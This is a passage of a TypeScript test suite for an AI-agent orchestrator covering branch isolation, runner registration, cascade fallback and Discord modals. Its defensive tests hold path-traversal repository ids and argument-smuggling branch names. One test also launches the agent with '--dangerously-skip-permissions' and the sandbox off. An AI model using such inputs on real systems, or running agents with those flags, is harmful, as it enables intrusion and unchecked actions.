  describe('3. Git Branch Isolation & Official agy CLI TaskExecutor', () => {
    it('checks out isolated continuation branch and invokes official agy binary with explicit --model and --effort', async () => {
      return withQueue('orch_exec_', async ({ dir, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'Implement swarm poller unit tests',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          pushBranch: true,
        });

        const invocations: Array<{ file: string; args: readonly string[]; cwd?: string }> = [];
        let currentBranch = 'main';
        const executor = new TaskExecutor({
          agyBinPath: 'agy',
          dirExistsFn: () => true,
          execFileFn: async (file, args, opts) => {
            const gitArgs = file === 'git' ? bareGitArgs(args) : [...args];
            invocations.push({ file, args: gitArgs, cwd: opts?.cwd as string | undefined });
            if (file === 'git' && gitArgs[0] === 'status') {
              return { stdout: ' M src/index.ts\n', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
              return { stdout: 'base-sha\n', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
              return { stdout: `${currentBranch}\n`, stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
              currentBranch = gitArgs[2] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'checkout') {
              currentBranch = gitArgs[1] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'branch' && gitArgs[1] === '-m') {
              currentBranch = gitArgs[3] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (
              file === 'git' &&
              gitArgs[0] === 'diff' &&
              gitArgs[1] === '--cached' &&
              gitArgs[2] === '--quiet'
            ) {
              throw Object.assign(new Error('staged changes'), { code: 1 });
            }
            if (file === 'gh' && gitArgs[0] === 'pr') {
              return { stdout: 'https://github.com/OtterBoops/agylity/pull/3\n', stderr: '' };
            }
            return { stdout: 'Task completed cleanly', stderr: '' };
          },
        });

        const result = await executor.execute(task);
        assert.equal(result.success, true);
        assert.ok(result.branchName?.startsWith('agy/'));
        assert.notEqual(result.branchName, 'main');
        const branchName = result.branchName!;

        assert.equal(invocations[0]?.file, 'git');
        assert.deepEqual(invocations[0]?.args, ['status', '--porcelain']);
        assert.equal(invocations[1]?.file, 'git');
        assert.deepEqual(invocations[1]?.args, [
          'stash',
          'push',
          '--include-untracked',
          '-m',
          `agylity ${task.id}`,
        ]);
        assert.equal(invocations[2]?.file, 'git');
        assert.deepEqual(invocations[2]?.args, ['checkout', 'main']);
        assert.equal(invocations[3]?.file, 'git');
        assert.deepEqual(invocations[3]?.args, ['pull', '--ff-only']);

        assert.equal(invocations[4]?.file, 'git');
        assert.deepEqual(invocations[4]?.args, ['rev-parse', '--verify', 'main^{commit}']);
        assert.equal(invocations[5]?.file, 'git');
        assert.deepEqual(invocations[5]?.args, ['checkout', '-B', branchName, 'main']);

        assert.equal(invocations[6]?.file, 'agy');
        assert.deepEqual(invocations[6]?.args, [
          '-p',
          'Implement swarm poller unit tests\n\n[Policy: Implement the requested changes on this branch, run the checks the repository defines (its formatter, linter, dead-code check, typecheck and test suite, as AGENTS.md or the project manifest describes), fix any failures, and commit your changes with a concise, descriptive commit message (referencing #<issue> if fixing an issue). Write the commit subject as a plain, natural imperative sentence such as "Add swarm poller unit tests", never prefixed with a conventional-commit type (fix:, feat:, docs(scope):, chore:, refactor:, or any type(scope): form). Do NOT add Co-authored-by trailers, override git author/committer identity, push, or open a pull request yourself.]\n\n[Instruction: If you create or edit any GitHub PR, Issue, or comment directly, append this footer on a new line at the end: "<sub>Automated by [Agylity](https://github.com/OtterBoops/agylity) · `gemini-4-argon` (high)<br>Independent review recommended.</sub>". Never mention runner hostnames, internal server paths, or worker IDs.]',
          '--dangerously-skip-permissions',
          '--settings',
          '{"enableTerminalSandbox":false}',
          '--model',
          'gemini-4-argon',
          '--effort',
          'high',
          '--output-format',
          'stream-json',
        ]);

        assert.ok(
          invocations.some(
            (inv) => inv.file === 'git' && inv.args[0] === 'push' && inv.args.includes(branchName)
          )
        );
      });
    });

    it('refuses to execute if branchName is main or master (Zero-Main-Mutation Guardrail)', async () => {
      return withQueue('orch_guard_', async ({ dir, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'Attempt main mutation',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
        });
        task.branchName = 'main';

        const executor = new TaskExecutor({
          dirExistsFn: () => true,
        });
        const res = await executor.execute(task);
        assert.equal(res.success, false);
        assert.ok(res.error?.includes('Branch isolation invariant violation'));
      });
    });

    it('refuses a repository id that would run outside the repos root', async () => {
      return withCoordinator(
        'orch_repo_id_traversal_',
        (dir) => ({
          coordinatorEnabled: true,
          repositories: [
            { id: 'agylity', name: 'agylity', path: path.join(dir, 'repo'), defaultBranch: 'main' },
          ],
        }),
        async ({ coordinator }) => {
          coordinator.onQuotaUpdated([
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini Flash',
              remainingFraction: 0.8,
              resetTime: new Date(Date.now() + 3600000).toISOString(),
              hoursUntilReset: 1,
              models: ['gemini-4-hydrogen'],
            },
          ]);

          for (const repositoryId of ['../../etc', '..', '/etc', '.hidden', 'a/b', 'a\\b']) {
            const res = await coordinator.dispatch({
              repositoryId,
              prompt: 'probe',
              requestedBy: 'probe',
              cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            });
            assert.equal(res.success, false, `accepted ${repositoryId}`);
            assert.match(String(res.error), /must be a configured repository or a plain slug/);
          }

          for (const repositoryId of ['agylity', 'not-configured-yet', 'my:repo@v1']) {
            const res = await coordinator.dispatch({
              repositoryId,
              prompt: 'probe',
              requestedBy: 'probe',
              cascade: [{ model: 'gemini-4-hydrogen', effort: 'medium' }],
            });
            assert.equal(res.success, true, `${repositoryId}: ${res.error}`);
          }
        }
      );
    });

    it('refuses a stored branch name that is not a usable ref, before it spends the run', async () => {
      return withQueue('orch_branch_ref_guard_', async ({ dir, queue }) => {
        const executor = new TaskExecutor({
          dirExistsFn: () => true,
          execFileFn: async () => {
            throw new Error('no git command may run for an unusable branch');
          },
        });

        for (const branchName of [
          '--force',
          '-B',
          'agy/x y',
          'agy/../escape',
          'agy/x.lock',
          'agy/x@{1}',
          'agy//x',
          'agy/x/',
        ]) {
          const task = queue.enqueue({
            repositoryName: 'agylity',
            repositoryPath: dir,
            prompt: 'Attempt a bogus branch',
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });
          task.branchName = branchName;

          const res = await executor.execute(task);
          assert.equal(res.success, false, `accepted ${JSON.stringify(branchName)}`);
          assert.match(String(res.error), /not a usable git branch name/, branchName);
        }
      });
    });

    it('passes the leased token via extraheader during clone and redacts it on failure', async () => {
      return withTempDir('orch_clone_guard_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));
        const leasedToken = 'ghp_secret_dummy_token_99999';

        try {
          const queue = new TaskQueue(db);
          const repoPath = path.join(dir, 'agylity');
          const task = queue.enqueue({
            repositoryName: 'agylity',
            repositoryPath: repoPath,
            cloneUrl: 'https://github.com/OtterBoops/agylity.git',
            prompt: 'Test remote clone',
            cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          });

          const invocations: Array<{ file: string; args: readonly string[] }> = [];
          const executor = new TaskExecutor({
            dirExistsFn: () => false,
            execFileFn: async (file, args) => {
              invocations.push({ file, args });
              if (file === 'git' && args[0] === '-c') {
                throw new Error(`fatal: could not read Username for ${leasedToken}@github.com`);
              }
              return { stdout: '', stderr: '' };
            },
          });

          const res = await executor.execute(task, { githubToken: leasedToken });
          assert.equal(res.success, false);
          assert.equal(invocations[0]?.file, 'git');
          assert.equal(invocations[0]?.args[0], '-c');
          assert.equal(
            invocations[0]?.args[1]?.includes('extraheader=AUTHORIZATION: basic '),
            true,
            'the clone must authenticate with the leased token'
          );
          const expectedBasic = Buffer.from(`x-access-token:${leasedToken}`, 'utf8').toString(
            'base64'
          );
          assert.equal(invocations[0]?.args[1]?.includes(expectedBasic), true);
          // The URL must never embed the token.
          assert.ok(!invocations[0]?.args.some((arg) => arg.includes(`${leasedToken}@`)));
          // Nor may it survive into the failure the coordinator stores.
          assert.ok(!res.error?.includes(leasedToken));
          assert.ok(res.error?.includes('[redacted]'));
        } finally {
          db.close();
        }
      });
    });

    it('builds whole-word continuation branch names that never end on a hyphen', () => {
      const branch = buildContinuationBranchName(
        'task-1793630699721-a4eb1c',
        'Tasks table is fucked on mobile. Possibly others too.'
      );
      assert.equal(branch, 'agy/a4eb1c-tasks-table-is-fucked-on-mobile');
      assert.ok(!branch.endsWith('-'));

      // A word too long for the budget is dropped rather than sliced mid-word.
      assert.equal(buildContinuationBranchName('task-1-abc', 'x'.repeat(80)), 'agy/abc-work');
    });

    it('reports a run that produced no commits as no_changes, not a failure or a success on main', async () => {
      return withQueue('orch_zerodiff_', async ({ dir, queue }) => {
        const task = queue.enqueue({
          repositoryName: 'agylity',
          repositoryPath: dir,
          prompt: 'Review the current discord bot modals',
          cascade: [{ model: 'gemini-4-argon', effort: 'high' }],
          pushBranch: true,
        });

        let currentBranch = 'main';
        const executor = new TaskExecutor({
          agyBinPath: 'agy',
          dirExistsFn: () => true,
          execFileFn: async (file, args) => {
            const gitArgs = file === 'git' ? bareGitArgs(args) : [...args];
            // Clean tree and zero commits ahead of base: the agent answered without editing anything.
            if (file === 'git' && gitArgs[0] === 'status') return { stdout: '', stderr: '' };
            if (file === 'git' && gitArgs[0] === 'rev-list') return { stdout: '0\n', stderr: '' };
            if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
              return { stdout: 'base-sha\n', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
              return { stdout: `${currentBranch}\n`, stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
              currentBranch = gitArgs[2] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            if (file === 'git' && gitArgs[0] === 'checkout') {
              currentBranch = gitArgs[1] ?? currentBranch;
              return { stdout: '', stderr: '' };
            }
            return {
              stdout: 'Executive Summary: the bot provides continuation dispatches',
              stderr: '',
            };
          },
        });

        const res = await executor.execute(task);
        assert.equal(res.noChanges, true);
        assert.equal(res.success, true);
        assert.notEqual(res.branchName, 'main');
      });
    });
  });

  describe('4. Outbound Long-Poll Swarm API & GitHub-Runner Registration Flow', () => {
    it('supports fallback shared-secret long-polling, token auth, and status callbacks', async () => {
      return withTempDir('orch_web_swarm_', async (dir) => {
        const store = new ConfigStore(path.join(dir, 'test.db'), {
          coordinatorEnabled: true,
          runnerSharedSecret: 'swarm-secret-token-999',
          repositories: [
            {
              id: 'agylity',
              name: 'Agylity',
              path: dir,
              defaultBranch: 'main',
            },
          ],
        });

        const sentryState = new SentryStateManager({ db: store.getDatabase() });
        sentryState.setState({
          version: 1,
          lastProbeAt: new Date().toISOString(),
          lastProbeSource: 'connect_rpc',
          pools: {
            gemini: {
              resetTime: new Date(Date.now() + 3600000).toISOString(),
              remainingFraction: 0.8,
              firedMilestones: [],
              lastAlertSentAt: null,
            },
          },
        });

        const { server, port } = await startWebServer({
          configStore: store,
          sentryState,
          host: '127.0.0.1',
          port: 0,
        });

        try {
          const baseUrl = `http://127.0.0.1:${port}`;

          const modelsRes = await ky.get(`${baseUrl}/api/models`).json<any>();
          assert.equal(modelsRes.defaultModel, 'gemini-helium');
          assert.equal(modelsRes.models.length, 12);
          const helium = modelsRes.models.find((m: any) => m.id === 'gemini-helium');
          assert.ok(helium, 'bundled catalog must offer Gemini Helium offline');
          assert.equal(helium.poolGroup, 'gemini');
          assert.ok(helium.supportedEfforts.includes('xhigh'));

          await assert.rejects(
            async () => {
              await ky.post(`${baseUrl}/api/tasks/poll`, {
                json: { runnerId: 'rogue-worker' },
                retry: 0,
              });
            },
            (err: any) => err.response?.status === 401
          );

          const dispRes = await ky
            .post(`${baseUrl}/api/dispatch`, {
              json: {
                repositoryId: 'agylity',
                prompt: 'Refactor Connect-RPC discovery',
                cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
                workerMode: 'headless',
              },
            })
            .json<any>();

          assert.equal(dispRes.success, true);
          assert.equal(dispRes.status, 'queued');
          assert.equal(dispRes.model, 'gemini-4-hydrogen');
          assert.ok(dispRes.taskId);

          const executedTasks: string[] = [];
          let currentBranch = 'main';
          const mockExecutor = new TaskExecutor({
            dirExistsFn: () => true,
            execFileFn: async (file, args) => {
              const gitArgs = file === 'git' ? bareGitArgs(args) : [...args];
              if (file === 'agy') executedTasks.push(file);
              if (file === 'git' && gitArgs[0] === 'status') {
                return { stdout: ' M src/index.ts\n', stderr: '' };
              }
              if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--verify') {
                return { stdout: 'base-sha\n', stderr: '' };
              }
              if (file === 'git' && gitArgs[0] === 'rev-parse' && gitArgs[1] === '--abbrev-ref') {
                return { stdout: `${currentBranch}\n`, stderr: '' };
              }
              if (file === 'git' && gitArgs[0] === 'checkout' && gitArgs[1] === '-B') {
                currentBranch = gitArgs[2] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (file === 'git' && gitArgs[0] === 'checkout') {
                currentBranch = gitArgs[1] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (file === 'git' && gitArgs[0] === 'branch' && gitArgs[1] === '-m') {
                currentBranch = gitArgs[3] ?? currentBranch;
                return { stdout: '', stderr: '' };
              }
              if (
                file === 'git' &&
                gitArgs[0] === 'diff' &&
                gitArgs[1] === '--cached' &&
                gitArgs[2] === '--quiet'
              ) {
                throw Object.assign(new Error('staged changes'), { code: 1 });
              }
              if (file === 'gh' && gitArgs[0] === 'pr') {
                return { stdout: 'https://github.com/OtterBoops/agylity/pull/4\n', stderr: '' };
              }
              return { stdout: '', stderr: '' };
            },
          });

          const worker = new RemoteSwarmRunner({
            coordinatorUrl: baseUrl,
            runnerId: 'runner-worker-1',
            sharedSecret: 'swarm-secret-token-999',
            executor: mockExecutor,
            execFileFn: async () => ({ stdout: '', stderr: '' }),
          });

          const claimedTask = await worker.pollOnce();
          assert.ok(claimedTask);
          assert.equal(claimedTask?.id, dispRes.taskId);
          assert.equal(claimedTask?.model, 'gemini-4-hydrogen');
          assert.equal(executedTasks.length, 1);

          const { tasks } = await ky.get(`${baseUrl}/api/tasks`).json<{ tasks: any[] }>();
          assert.equal(tasks[0]?.status, 'completed');
          assert.ok(tasks[0]?.branchName?.startsWith('agy/'));

          const runnersRes = await ky
            .get(`${baseUrl}/api/runners`)
            .json<{ runners: any[]; credentialsAvailable: boolean }>();
          const workers = runnersRes.runners;
          assert.equal(runnersRes.credentialsAvailable, false);
          assert.equal(workers.length, 1);
          assert.equal(workers[0]?.runnerId, 'runner-worker-1');
          assert.equal(workers[0]?.status, 'idle');
          assert.equal(workers[0]?.activeTaskId, undefined);
          assert.equal(workers[0]?.systemInfo?.nodeVersion, undefined);
        } finally {
          await closeWebServer(server);

          store.close();
        }
      });
    });

    it('completes full GitHub-Runner registration flow (one-time agyr_reg_ exchange -> persistent agyr_run_ state -> label routing -> pause/resume -> revoke requeue)', async () => {
      return withTempDir('orch_gh_runners_', async (dir) => {
        const store = new ConfigStore(path.join(dir, 'test.db'), {
          coordinatorEnabled: true,
          repositories: [
            {
              id: 'agylity',
              name: 'Agylity',
              path: dir,
              defaultBranch: 'main',
            },
          ],
        });

        const sentryState = new SentryStateManager({ db: store.getDatabase() });
        sentryState.setState({
          version: 1,
          lastProbeAt: new Date().toISOString(),
          lastProbeSource: 'connect_rpc',
          pools: {
            gemini: {
              resetTime: new Date(Date.now() + 3600000).toISOString(),
              remainingFraction: 0.8,
              firedMilestones: [],
              lastAlertSentAt: null,
            },
          },
        });

        const { server, port } = await startWebServer({
          configStore: store,
          sentryState,
          host: '127.0.0.1',
          port: 0,
        });

        try {
          const baseUrl = `http://127.0.0.1:${port}`;
          const runner1StatePath = path.join(dir, 'runner1.json');
          const runner2StatePath = path.join(dir, 'runner2.json');

          const reg1 = await ky
            .post(`${baseUrl}/api/runners/registration-token`, {
              json: {
                nameHint: 'linux-runner-1',
                labels: ['docker', 'linux'],
              },
            })
            .json<any>();
          assert.ok(reg1.registrationToken.startsWith('agyr_reg_'));

          const reg2 = await ky
            .post(`${baseUrl}/api/runners/registration-token`, {
              json: {
                nameHint: 'desktop-gpu',
                labels: ['windows', 'gpu'],
              },
            })
            .json<any>();
          assert.ok(reg2.registrationToken.startsWith('agyr_reg_'));

          const mockExecutor = new TaskExecutor({
            dirExistsFn: () => true,
            execFileFn: async () => ({ stdout: 'done', stderr: '' }),
          });

          const worker1 = new RemoteSwarmRunner({
            coordinatorUrl: baseUrl,
            registrationToken: reg1.registrationToken,
            runnerStatePath: runner1StatePath,
            executor: mockExecutor,
            execFileFn: async () => ({ stdout: '', stderr: '' }),
          });
          const regRecord1 = await worker1.registerIfNeeded();
          assert.ok(regRecord1);
          assert.equal(regRecord1?.name, 'linux-runner-1');
          assert.deepEqual(regRecord1?.labels, ['docker', 'linux']);
          assert.ok(worker1.getRunnerToken()?.startsWith('agyr_run_'));

          await ky.post(`${baseUrl}/api/tasks/poll`, {
            headers: { Authorization: `Bearer ${worker1.getRunnerToken()}` },
            json: { timeoutMs: 0 },
            retry: 0,
          });

          await assert.rejects(
            async () => {
              await ky.post(`${baseUrl}/api/runners/register`, {
                json: { registrationToken: reg1.registrationToken },
                retry: 0,
              });
            },
            (err: any) => err.response?.status === 401
          );

          const worker1Restarted = new RemoteSwarmRunner({
            coordinatorUrl: baseUrl,
            runnerStatePath: runner1StatePath,
            executor: mockExecutor,
            execFileFn: async () => ({ stdout: '', stderr: '' }),
          });
          assert.equal(worker1Restarted.getRunnerId(), worker1.getRunnerId());
          assert.equal(worker1Restarted.getRunnerToken(), worker1.getRunnerToken());

          const worker2 = new RemoteSwarmRunner({
            coordinatorUrl: baseUrl,
            registrationToken: reg2.registrationToken,
            runnerStatePath: runner2StatePath,
            executor: mockExecutor,
            execFileFn: async () => ({ stdout: '', stderr: '' }),
          });
          await worker2.registerIfNeeded();
          assert.ok(worker2.getRunnerToken()?.startsWith('agyr_run_'));

          const gpuDispatch = await ky
            .post(`${baseUrl}/api/dispatch`, {
              json: {
                repositoryId: 'agylity',
                prompt: 'Run GPU shader compilation benchmark',
                workerMode: 'visible',
                requiredLabels: ['gpu'],
              },
            })
            .json<any>();
          assert.equal(gpuDispatch.success, true);

          const claimAttemptByRunner1 = await worker1Restarted.pollOnce();
          assert.equal(claimAttemptByRunner1, null);

          const claimedByRunner2 = await worker2.pollOnce();
          assert.equal(claimedByRunner2?.id, gpuDispatch.taskId);

          const headlessDispatch = await ky
            .post(`${baseUrl}/api/dispatch`, {
              json: {
                repositoryId: 'agylity',
                prompt: 'Headless container task',
                workerMode: 'headless',
                requiredLabels: ['docker'],
              },
            })
            .json<any>();

          const pauseRes = await ky
            .patch(`${baseUrl}/api/runners/${encodeURIComponent(worker1.getRunnerId())}`, {
              json: { enabled: false },
            })
            .json<any>();
          assert.equal(pauseRes.runner.enabled, false);

          const claimWhilePaused = await worker1Restarted.pollOnce();
          assert.equal(claimWhilePaused, null);

          await ky.patch(`${baseUrl}/api/runners/${encodeURIComponent(worker1.getRunnerId())}`, {
            json: { enabled: true },
          });
          const claimAfterResume = await worker1Restarted.pollOnce();
          assert.equal(claimAfterResume?.id, headlessDispatch.taskId);

          const delRes = await ky
            .delete(`${baseUrl}/api/runners/${encodeURIComponent(worker1.getRunnerId())}`)
            .json<any>();
          assert.equal(delRes.revoked, true);

          await assert.rejects(
            async () => {
              await worker1Restarted.pollOnce();
            },
            (err: any) => err.response?.status === 401
          );
        } finally {
          await closeWebServer(server);

          store.close();
        }
      });
    });

    it('never claims a task for a long-poll whose client has already gone', async () => {
      return withTempDir('orch_poll_gone_', async (dir) => {
        const store = new ConfigStore(path.join(dir, 'test.db'), { coordinatorEnabled: true });
        const sentryState = new SentryStateManager({ db: store.getDatabase() });
        sentryState.setState({
          version: 1,
          lastProbeAt: new Date().toISOString(),
          lastProbeSource: 'connect_rpc',
          pools: {
            gemini: {
              resetTime: new Date(Date.now() + 3600000).toISOString(),
              remainingFraction: 0.8,
              firedMilestones: [],
              lastAlertSentAt: null,
            },
          },
        });

        try {
          const coordinator = new Coordinator({ configStore: store, sentryState });
          const task = coordinator.queue.enqueue({
            repositoryName: 'agylity',
            prompt: 'Only a live client may read this',
            cascade: [{ model: 'gemini-4-hydrogen', effort: 'high' }],
          });

          const gone = new AbortController();
          gone.abort();
          const stranded = await coordinator.pollForTask(
            { runnerId: 'runner-gone', timeoutMs: 5000 },
            gone.signal
          );
          assert.equal(stranded, null);
          assert.equal(coordinator.queue.getTask(task.id)?.status, 'queued');

          const live = await coordinator.pollForTask({ runnerId: 'runner-live', timeoutMs: 0 });
          assert.equal(live?.id, task.id);
        } finally {
          store.close();
        }
      });
    });

    it('clamps a client-supplied poll timeout into a finite 0..30000 window', () => {
      assert.equal(clampPollTimeoutMs(Number.NaN), 0);
      assert.equal(clampPollTimeoutMs(Number.POSITIVE_INFINITY), 30000);
      assert.equal(clampPollTimeoutMs(-5), 0);
      assert.equal(clampPollTimeoutMs(1e12), 30000);
      assert.equal(clampPollTimeoutMs(2500), 2500);
      assert.equal(clampPollTimeoutMs('nope'), 0);
      assert.equal(clampPollTimeoutMs(12.9), 12);
    });

    it('returns null at once instead of arming a timer for a NaN poll timeout', async () => {
      return withTempDir('orch_poll_nan_', async (dir) => {
        const store = new ConfigStore(path.join(dir, 'test.db'), { coordinatorEnabled: true });
        const sentryState = new SentryStateManager({ db: store.getDatabase() });
        try {
          const coordinator = new Coordinator({ configStore: store, sentryState });

          const startedAt = Date.now();
          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-nan',
            timeoutMs: Number.NaN,
          });
          const elapsedMs = Date.now() - startedAt;

          assert.equal(claimed, null);
          assert.ok(elapsedMs < 1000, `poll returned after ${elapsedMs}ms`);
        } finally {
          store.close();
        }
      });
    });

    it('claims on a dispatchable fallback hop when the primary pool is blocked', async () => {
      return withTempDir('orch_poll_cascade_', async (dir) => {
        const db = new AppDatabase(path.join(dir, 'test.db'));
        try {
          const configStore = new ConfigStore(db, {
            coordinatorEnabled: false,
            defaultDispatchModel: 'claude-sonnet-5-5',
            poolGroupPolicies: {
              claude: { alertsEnabled: true, dispatchEnabled: false },
              gemini: { alertsEnabled: true, dispatchEnabled: true },
            },
            repositories: [
              { id: 'agylity', name: 'OtterBoops/agylity', path: dir, defaultBranch: 'main' },
            ],
          });
          const sentryState = new SentryStateManager({ db });
          const coordinator = new Coordinator({ configStore, sentryState });

          coordinator.onQuotaUpdated([
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini Argon',
              remainingFraction: 0.8,
              resetTime: new Date(Date.now() + 6 * 3600_000).toISOString(),
              hoursUntilReset: 6,
              models: ['Gemini 4 Argon'],
            },
          ]);

          const task = coordinator.queue.enqueue({
            repositoryName: 'agylity',
            prompt: 'Primary pool is paused, the fallback is not',
            cascade: [
              { model: 'claude-sonnet-5-5', effort: 'high' },
              { model: 'gemini-4-argon', effort: 'high' },
            ],
          });

          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-cascade',
            timeoutMs: 0,
          });
          assert.equal(claimed?.id, task.id);
          assert.equal(claimed?.model, 'gemini-4-argon');
          assert.equal(claimed?.poolGroup, 'gemini');
        } finally {
          db.close();
        }
      });
    });

    it('stores only eligibility-passed hops in the cascade of a claimed task', async () => {
      return withCoordinator(
        'orch_poll_cascade_filter_',
        (dir) => ({
          coordinatorEnabled: false,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: false },
            gemini: { alertsEnabled: true, dispatchEnabled: true },
          },
          repositories: [
            { id: 'agylity', name: 'OtterBoops/agylity', path: dir, defaultBranch: 'main' },
          ],
        }),
        async ({ db, coordinator }) => {
          coordinator.onQuotaUpdated([
            {
              poolId: 'gemini',
              poolGroup: 'gemini',
              displayName: 'Gemini Argon',
              remainingFraction: 0.8,
              resetTime: new Date(Date.now() + 6 * 3600_000).toISOString(),
              hoursUntilReset: 6,
              models: ['Gemini 4 Argon'],
            },
          ]);

          const task = coordinator.queue.enqueue({
            repositoryName: 'agylity',
            prompt: 'Rejected hops must not ride in the failover chain',
            cascade: [
              { model: 'claude-sonnet-5-5', effort: 'high' },
              { model: 'gemini-4-argon', effort: 'medium' },
              { model: 'claude-opus-5-5', effort: 'high' },
            ],
          });

          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-cascade-filter',
            timeoutMs: 0,
          });
          assert.equal(claimed?.id, task.id);
          assert.equal(claimed?.model, 'gemini-4-argon');
          assert.equal(claimed?.effort, 'medium');
          assert.deepEqual(claimed?.cascade, [{ model: 'gemini-4-argon', effort: 'medium' }]);

          const row = db
            .getRawDb()
            .prepare('SELECT candidate_models_json FROM swarm_tasks WHERE id = ?')
            .get(task.id) as { candidate_models_json?: string } | undefined;
          assert.deepEqual(JSON.parse(row?.candidate_models_json ?? '[]'), [
            { model: 'gemini-4-argon', effort: 'medium' },
          ]);
        }
      );
    });

    it('keeps an ineligible fallback hop out of the cascade when the primary is allowed', async () => {
      return withCoordinator(
        'orch_poll_cascade_primary_',
        (dir) => ({
          coordinatorEnabled: false,
          defaultDispatchModel: 'claude-sonnet-5-5',
          poolGroupPolicies: {
            claude: { alertsEnabled: true, dispatchEnabled: true },
            gemini: { alertsEnabled: true, dispatchEnabled: false },
          },
          repositories: [
            { id: 'agylity', name: 'OtterBoops/agylity', path: dir, defaultBranch: 'main' },
          ],
        }),
        async ({ coordinator }) => {
          coordinator.onQuotaUpdated([
            {
              poolId: 'claude',
              poolGroup: 'claude',
              displayName: 'Claude Sonnet',
              remainingFraction: 0.8,
              resetTime: new Date(Date.now() + 6 * 3600_000).toISOString(),
              hoursUntilReset: 6,
              models: ['Claude Sonnet'],
            },
          ]);

          const task = coordinator.queue.enqueue({
            repositoryName: 'agylity',
            prompt: 'Primary is dispatchable; the fallback pool is disabled',
            cascade: [
              { model: 'claude-sonnet-5-5', effort: 'high' },
              { model: 'gemini-4-argon', effort: 'high' },
            ],
          });

          const claimed = await coordinator.pollForTask({
            runnerId: 'runner-cascade-primary',
            timeoutMs: 0,
          });
          assert.equal(claimed?.id, task.id);
          assert.equal(claimed?.model, 'claude-sonnet-5-5');
          assert.deepEqual(claimed?.cascade, [{ model: 'claude-sonnet-5-5', effort: 'high' }]);
        }
      );
    });

    it('parses worker-cli flags and environment variables accurately', () => {
      const opts = parseRunnerCliArgs(
        [
          '--url',
          'http://coordinator.example.internal:8484',
          '--token',
          'agyr_reg_123456',
          '--name',
          'runner-node-1',
          '--mode',
          'headless',
          '--labels',
          'docker,linux,swarm',
        ],
        {}
      );
      assert.equal(opts.coordinatorUrl, 'http://coordinator.example.internal:8484');
      assert.equal(opts.registrationToken, 'agyr_reg_123456');
      assert.equal(opts.runnerToken, undefined);
      assert.equal(opts.runnerName, 'runner-node-1');
      assert.deepEqual(opts.labels, ['docker', 'linux', 'swarm']);
    });
  });

  describe('5. Discord Modal Shape & Pool Alert Inheritance', () => {
    it('builds a Components V2 modal whose model and effort are selects scoped to the pool', () => {
      const selectRow = createRepoSelectMenu(
        [{ id: 'agylity', name: 'Agylity', path: '/repos/agylity' }],
        'gemini'
      );
      const menuJson = selectRow.components[0]?.toJSON() as any;
      assert.equal(menuJson.custom_id, 'repo_select:gemini');

      const modal = createDispatchModal('agylity', 'Agylity', {
        includeModelInput: true,
        defaultModel: 'gemini-4-argon',
        poolGroup: 'claude',
      });
      const data = modal.toJSON() as any;
      assert.equal(data.custom_id, 'modal_dispatch:agylity:claude');

      // Labels (type 18) only: mixing labels with legacy action rows is an invalid modal.
      assert.deepEqual(
        data.components.map((c: any) => c.type),
        [18, 18, 18]
      );
      assert.equal(data.components[0].component.custom_id, 'task_prompt');

      const modelSelect = data.components[1].component;
      assert.equal(modelSelect.custom_id, 'task_model');
      assert.ok(modelSelect.options.length > 0);
      assert.ok(modelSelect.options.every((o: any) => !o.value.startsWith('gemini-')));
      assert.equal(modelSelect.options.find((o: any) => o.default)?.value, 'claude-sonnet-5-5');

      const effortSelect = data.components[2].component;
      assert.equal(effortSelect.custom_id, 'task_effort');
      assert.deepEqual(
        effortSelect.options.map((o: any) => o.value),
        ['low', 'medium', 'high', 'xhigh']
      );
    });
  });

  describe('6. Strict Single-User Binding (Explicit Owner & TOFU Pinning)', () => {
    it('parses DISCORD_OWNER_USER_ID from environment and resolves in ConfigStore', () => {
      const parsed = parseRawEnv({ DISCORD_OWNER_USER_ID: '  998877665544332211  ' });
      assert.equal(parsed.discordOwnerUserId, '998877665544332211');

      const { dir, cleanup } = makeTempDir('owner_cfg_');
      const store = new ConfigStore(path.join(dir, 'test.db'), parsed);
      assert.equal(store.resolveConfig().discordOwnerUserId, '998877665544332211');

      // Env wins over a SQLite override for the same key.
      store.setOverride('discordOwnerUserId', '112233445566778899');
      assert.equal(store.resolveConfig().discordOwnerUserId, '998877665544332211');
      assert.equal(store.resolveConfig().discordPingOwner, true);

      store.setOverride('discordPingOwner', false);
      assert.equal(store.resolveConfig().discordPingOwner, false);

      store.close();
      cleanup();
    });

    it('pings the owner in Discord alert embeds by default and respects the discordPingOwner toggle', async () => {
      const sentPayloads: any[] = [];
      const mockClient: any = {
        on: () => {},
        channels: {
          fetch: async () => ({
            isTextBased: () => true,
